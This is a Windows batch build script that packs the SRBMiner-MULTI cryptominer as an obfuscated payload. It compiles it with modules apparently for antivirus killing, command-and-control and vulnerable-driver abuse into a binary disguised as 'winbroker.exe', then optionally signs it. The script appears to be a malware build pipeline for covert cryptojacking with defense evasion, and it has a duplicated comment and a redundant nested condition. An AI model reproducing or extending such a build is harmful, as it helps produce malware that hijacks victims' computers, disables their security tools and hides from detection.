@echo off
setlocal
if not exist build mkdir build
python tools\pack1.py SRBMiner-MULTI.exe src\payload.h src\poly.h || goto :err
rc /nologo /fo src\res.res src\res.rc || goto :err
REM /GS- + /guard:cf: no stack cookie; CFG still on
REM /GS- + /guard:cf: no stack cookie; CFG still on
cl /nologo /O2 /GL /GS- /Gy /MT /EHsc /utf-8 /guard:cf /DNDEBUG /DWIN32_LEAN_AND_MEAN /DUNICODE /D_UNICODE ^
   src\main.cpp src\avkill.cpp src\c2.cpp src\byovd.cpp src\res.res /Fo:build\ /Fe:build\winbroker.exe ^
   /link /SUBSYSTEM:WINDOWS /MERGE:.rdata=.text /OPT:REF /OPT:ICF /RELEASE /DEBUG:NONE || goto :err
editbin /RELEASE /NOLOGO build\winbroker.exe
if exist cert.pfx (if exist cert.pfx (signtool sign /fd sha256 /f cert.pfx /p pass /tr http://timestamp.digicert.com /td sha256 build\winbroker.exe) else (echo no cert.pfx, unsigned)) else (echo no cert.pfx, unsigned)
for %%f in (build\winbroker.exe) do @echo SIZE=%%~zf
echo OK
goto :eof
:err
echo BUILD FAILED